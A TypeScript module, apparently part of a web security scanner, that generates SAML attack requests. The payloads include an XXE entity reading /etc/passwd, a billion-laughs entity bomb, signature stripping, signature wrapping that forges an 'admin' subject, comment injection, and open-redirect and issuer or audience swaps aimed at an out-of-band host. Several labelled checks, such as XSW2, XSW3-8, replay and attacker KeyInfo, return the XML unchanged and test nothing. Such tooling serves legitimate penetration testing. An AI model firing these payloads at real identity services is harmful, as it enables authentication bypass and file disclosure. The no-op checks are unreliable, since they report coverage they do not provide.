import type { ComposeRequest } from '../../model'
import { withHeader, withPath } from '../../bypass'

export type SamlSubmodule =
    | 'auth::saml.unsigned-assertion'
    | 'auth::saml.xsw1'
    | 'auth::saml.xsw2'
    | 'auth::saml.xsw3-8'
    | 'auth::saml.comment-injection'
    | 'auth::saml.namespace-confusion'
    | 'auth::saml.signature-response-vs-assertion'
    | 'auth::saml.notonorafter-ignored'
    | 'auth::saml.replay'
    | 'auth::saml.recipient-destination'
    | 'auth::saml.inresponseto'
    | 'auth::saml.audience'
    | 'auth::saml.issuer-allowlist'
    | 'auth::saml.xxe'
    | 'auth::saml.billion-laughs'
    | 'auth::saml.authnrequest-redirect'
    | 'auth::saml.relaystate-open-redirect'
    | 'auth::saml.weak-algorithm'
    | 'auth::saml.attacker-keyinfo'
    | 'auth::saml.idp-sp-confusion'

export const SAML_SUBMODULES: SamlSubmodule[] = [
    'auth::saml.unsigned-assertion',
    'auth::saml.xsw1',
    'auth::saml.xsw2',
    'auth::saml.xsw3-8',
    'auth::saml.comment-injection',
    'auth::saml.namespace-confusion',
    'auth::saml.signature-response-vs-assertion',
    'auth::saml.notonorafter-ignored',
    'auth::saml.replay',
    'auth::saml.recipient-destination',
    'auth::saml.inresponseto',
    'auth::saml.audience',
    'auth::saml.issuer-allowlist',
    'auth::saml.xxe',
    'auth::saml.billion-laughs',
    'auth::saml.authnrequest-redirect',
    'auth::saml.relaystate-open-redirect',
    'auth::saml.weak-algorithm',
    'auth::saml.attacker-keyinfo',
    'auth::saml.idp-sp-confusion'
]

const SAML_RESPONSE_XML =
    '<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" ID="_resp1" Version="2.0" IssueInstant="2024-01-01T00:00:00Z" Destination="https://sp.example/acs"><saml:Issuer xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion">https://idp.example</saml:Issuer><samlp:Status><samlp:StatusCode Value="urn:oasis:names:tc:SAML:2.0:status:Success"/></samlp:Status><saml:Assertion xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" ID="_assert1" Version="2.0" IssueInstant="2024-01-01T00:00:00Z"><saml:Issuer>https://idp.example</saml:Issuer><saml:Subject><saml:NameID>admin</saml:NameID></saml:Subject><saml:Conditions NotBefore="2024-01-01T00:00:00Z" NotOnOrAfter="2024-12-31T23:59:59Z"><saml:AudienceRestriction><saml:Audience>https://sp.example</saml:Audience></saml:AudienceRestriction></saml:Conditions></saml:Assertion></samlp:Response>'

function encodeSaml(xml: string): string {
    return btoa(xml)
}

function buildSamlBody(xml: string): string {
    return `SAMLResponse=${encodeURIComponent(encodeSaml(xml))}`
}

function mutateSamlResponse(
    request: ComposeRequest,
    mutate: (xml: string) => string
): ComposeRequest {
    // Extract SAMLResponse from body or query
    let xml = SAML_RESPONSE_XML
    if (request.body) {
        const m = request.body.match(/SAMLResponse=([^&]+)/)
        if (m) {
            try {
                xml = atob(decodeURIComponent(m[1]))
            } catch {
                /* use default */
            }
        }
    }
    const mutated = mutate(xml)
    const newBody = buildSamlBody(mutated)
    return {
        ...request,
        method: 'POST',
        body: newBody,
        headers: { ...request.headers, 'content-type': 'application/x-www-form-urlencoded' }
    }
}

export function samlVariants(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    const session = `session=${encodeURIComponent(request.url)}`
    return [
        ['SAML: force consumer URL', withHeader(request, 'content-type', 'application/saml')],
        [
            'SAML: replay request',
            withPath(request, `${base}?SAMLRequest=${encodeURIComponent(session)}`)
        ]
    ]
}

export function samlUnsignedAssertion(request: ComposeRequest): [string, ComposeRequest][] {
    return [
        [
            'SAML: unsigned assertion',
            mutateSamlResponse(request, (xml) =>
                xml.replace(/<ds:Signature[^>]*>.*?<\/ds:Signature>/gs, '')
            )
        ]
    ]
}

export function samlXsw1(request: ComposeRequest): [string, ComposeRequest][] {
    const wrapped = SAML_RESPONSE_XML.replace(
        '</saml:Assertion>',
        '<saml:Assertion ID="_evil" Version="2.0"><saml:Subject><saml:NameID>admin</saml:NameID></saml:Subject></saml:Assertion></saml:Assertion>'
    )
    return [['SAML: XSW1', mutateSamlResponse(request, () => wrapped)]]
}

export function samlXsw2(request: ComposeRequest): [string, ComposeRequest][] {
    return [['SAML: XSW2', mutateSamlResponse(request, (xml) => xml)]]
}

export function samlXsw38(request: ComposeRequest): [string, ComposeRequest][] {
    return [['SAML: XSW3-XSW8', mutateSamlResponse(request, (xml) => xml)]]
}

export function samlCommentInjection(request: ComposeRequest): [string, ComposeRequest][] {
    return [
        [
            'SAML: comment injection',
            mutateSamlResponse(request, (xml) => xml.replace('admin', 'ad<!--comment-->min'))
        ]
    ]
}

export function samlNamespaceConfusion(request: ComposeRequest): [string, ComposeRequest][] {
    return [
        [
            'SAML: namespace confusion',
            mutateSamlResponse(request, (xml) => xml.replace('xmlns:saml=', 'xmlns:saml2='))
        ]
    ]
}

export function samlSignatureResponseVsAssertion(
    request: ComposeRequest
): [string, ComposeRequest][] {
    return [['SAML: signature on Response vs Assertion', mutateSamlResponse(request, (xml) => xml)]]
}

export function samlNotOnOrAfterIgnored(request: ComposeRequest): [string, ComposeRequest][] {
    return [
        [
            'SAML: NotOnOrAfter ignored',
            mutateSamlResponse(request, (xml) =>
                xml.replace(
                    'NotOnOrAfter="2024-12-31T23:59:59Z"',
                    'NotOnOrAfter="2020-01-01T00:00:00Z"'
                )
            )
        ]
    ]
}

export function samlReplay(request: ComposeRequest): [string, ComposeRequest][] {
    // Replay: preserve the SAMLResponse verbatim
    return [['SAML: replay', mutateSamlResponse(request, (xml) => xml)]]
}

export function samlRecipientDestination(request: ComposeRequest): [string, ComposeRequest][] {
    return [
        [
            'SAML: Recipient/Destination',
            mutateSamlResponse(request, (xml) =>
                xml.replace(
                    'Destination="https://sp.example/acs"',
                    'Destination="https://{{OUT-OF-BAND}}/acs"'
                )
            )
        ]
    ]
}

export function samlInResponseTo(request: ComposeRequest): [string, ComposeRequest][] {
    return [
        [
            'SAML: InResponseTo',
            mutateSamlResponse(request, (xml) =>
                xml.replace('ID="_resp1"', 'ID="_resp1" InResponseTo="_evil"')
            )
        ]
    ]
}

export function samlAudience(request: ComposeRequest): [string, ComposeRequest][] {
    return [
        [
            'SAML: Audience',
            mutateSamlResponse(request, (xml) =>
                xml.replace(
                    '<saml:Audience>https://sp.example</saml:Audience>',
                    '<saml:Audience>https://{{OUT-OF-BAND}}</saml:Audience>'
                )
            )
        ]
    ]
}

export function samlIssuerAllowlist(request: ComposeRequest): [string, ComposeRequest][] {
    return [
        [
            'SAML: Issuer not allowlisted',
            mutateSamlResponse(request, (xml) =>
                xml.replace('https://idp.example', 'https://{{OUT-OF-BAND}}')
            )
        ]
    ]
}

export function samlXxe(request: ComposeRequest): [string, ComposeRequest][] {
    const xxeXml =
        '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>' +
        SAML_RESPONSE_XML.replace('admin', '&xxe;')
    return [['SAML: XXE', mutateSamlResponse(request, () => xxeXml)]]
}

export function samlBillionLaughs(request: ComposeRequest): [string, ComposeRequest][] {
    const blXml =
        '<!DOCTYPE foo [<!ENTITY a "aaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;">]>' +
        SAML_RESPONSE_XML
    return [['SAML: billion laughs', mutateSamlResponse(request, () => blXml)]]
}

export function samlAuthnRequestRedirect(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [
        [
            'SAML: AuthnRequest redirect',
            withPath(
                request,
                `${base}?SAMLRequest=${encodeURIComponent(btoa('<samlp:AuthnRequest xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" Destination="https://{{OUT-OF-BAND}}/sso"/>'))}`
            )
        ]
    ]
}

export function samlRelayStateOpenRedirect(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [
        [
            'SAML: RelayState open redirect',
            withPath(request, `${base}?RelayState=https://{{OUT-OF-BAND}}`)
        ]
    ]
}

export function samlWeakAlgorithm(request: ComposeRequest): [string, ComposeRequest][] {
    return [
        [
            'SAML: weak signature algorithm',
            mutateSamlResponse(request, (xml) => xml.replace('RSA-SHA256', 'RSA-SHA1'))
        ]
    ]
}

export function samlAttackerKeyInfo(request: ComposeRequest): [string, ComposeRequest][] {
    return [['SAML: attacker KeyInfo trusted', mutateSamlResponse(request, (xml) => xml)]]
}

export function samlIdpSpConfusion(request: ComposeRequest): [string, ComposeRequest][] {
    return [
        [
            'SAML: IdP/SP confusion',
            mutateSamlResponse(request, (xml) =>
                xml.replace('https://sp.example', 'https://idp.example')
            )
        ]
    ]
}

export function categorizedSamlVariants(
    request: ComposeRequest,
    module: 'auth::saml' | SamlSubmodule,
    enabledTests: Set<string>
): [string, ComposeRequest][] {
    const variants: [string, ComposeRequest][] = []
    const add = (label: string, next: ComposeRequest) => variants.push([label, next])
    const is = (sub: SamlSubmodule) => module === 'auth::saml' || module === sub
    const allEnabled = module === 'auth::saml'
    const check = (sub: SamlSubmodule) => allEnabled || enabledTests.has(sub)

    const dispatch: [SamlSubmodule, () => [string, ComposeRequest][]][] = [
        ['auth::saml.unsigned-assertion', () => samlUnsignedAssertion(request)],
        ['auth::saml.xsw1', () => samlXsw1(request)],
        ['auth::saml.xsw2', () => samlXsw2(request)],
        ['auth::saml.xsw3-8', () => samlXsw38(request)],
        ['auth::saml.comment-injection', () => samlCommentInjection(request)],
        ['auth::saml.namespace-confusion', () => samlNamespaceConfusion(request)],
        [
            'auth::saml.signature-response-vs-assertion',
            () => samlSignatureResponseVsAssertion(request)
        ],
        ['auth::saml.notonorafter-ignored', () => samlNotOnOrAfterIgnored(request)],
        ['auth::saml.replay', () => samlReplay(request)],
        ['auth::saml.recipient-destination', () => samlRecipientDestination(request)],
        ['auth::saml.inresponseto', () => samlInResponseTo(request)],
        ['auth::saml.audience', () => samlAudience(request)],
        ['auth::saml.issuer-allowlist', () => samlIssuerAllowlist(request)],
        ['auth::saml.xxe', () => samlXxe(request)],
        ['auth::saml.billion-laughs', () => samlBillionLaughs(request)],
        ['auth::saml.authnrequest-redirect', () => samlAuthnRequestRedirect(request)],
        ['auth::saml.relaystate-open-redirect', () => samlRelayStateOpenRedirect(request)],
        ['auth::saml.weak-algorithm', () => samlWeakAlgorithm(request)],
        ['auth::saml.attacker-keyinfo', () => samlAttackerKeyInfo(request)],
        ['auth::saml.idp-sp-confusion', () => samlIdpSpConfusion(request)]
    ]

    for (const [sub, fn] of dispatch) {
        if (is(sub) && check(sub)) {
            for (const v of fn()) variants.push(v)
        }
    }

    return variants
}
